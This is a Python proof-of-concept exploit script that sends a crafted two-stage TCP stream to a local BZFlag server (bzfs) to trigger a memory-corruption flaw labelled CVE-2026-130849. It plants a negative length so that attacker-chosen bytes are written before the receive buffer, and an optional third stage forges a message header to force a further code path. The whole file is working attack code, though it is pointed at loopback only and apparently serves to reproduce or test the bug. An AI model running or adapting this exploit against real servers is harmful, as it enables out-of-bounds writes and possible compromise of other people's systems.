#!/usr/bin/env python3
"""Drive CVE-2026-130849's two-stage TCP stream into a loopback bzfs.

Stage 1 declares len=1024 and plants little-endian -1056 in the last four
body bytes, so the pinned receive() leaves tcplen at -32. Stage 2 sends 20
chosen bytes, which the pinned receive() writes before tcpmsg at -32..-13.
Loopback only; no external address is contacted.
"""
import argparse
import socket
import struct
import time

parser = argparse.ArgumentParser()
parser.add_argument("--port", type=int, default=45554)
parser.add_argument("--marker", default="TAUFTAUFTAUFTAUFTAUF")
parser.add_argument("--stage3", action="store_true",
                    help="complete a header after the two corrupt writes to force getTargetIP()")
parser.add_argument("--safe", action="store_true",
                    help="len=1020 control: no planted offset, no corruption")
args = parser.parse_args()

s = socket.create_connection(("127.0.0.1", args.port), timeout=5)
s.settimeout(5)
s.sendall(b"BZFLAG\r\n\r\n")
print("handshake_sent BZFLAG CRLF CRLF", flush=True)
time.sleep(0.3)
try:
    print("handshake_recv=%r" % s.recv(256), flush=True)
except OSError as e:
    print("handshake_recv_error=%s" % e, flush=True)
decl = 1020 if args.safe else 1024
header = struct.pack(">HH", decl, 0x0001)  # network order, code != MsgUDPLinkEstablished
body = bytearray(b"A" * decl)
if not args.safe:
    body[-4:] = struct.pack("<i", -1056)
s.sendall(header + bytes(body))
print("stage1_sent bytes=%d safe=%s planted=%s" %
      (4 + len(body), args.safe, "no" if args.safe else -1056), flush=True)
time.sleep(0.6)
s.sendall(args.marker.encode("ascii"))
print("stage2_sent bytes=%d marker=%s" % (len(args.marker), args.marker), flush=True)
if args.stage3:
    # tcpmsg-12 is the current read offset; 16 bytes advance it to 4, with
    # the last four landing in tcpmsg[0..3] as len=0, code=0x0001.
    third = b"P" * 12 + struct.pack(">HH", 0, 1)
    s.sendall(third)
    print("stage3_sent bytes=%d header=len0,code1" % len(third), flush=True)
    time.sleep(0.6)
try:
    print("recv_after=%r" % s.recv(256), flush=True)
except OSError as e:
    print("recv_after_error=%s" % e, flush=True)
s.close()
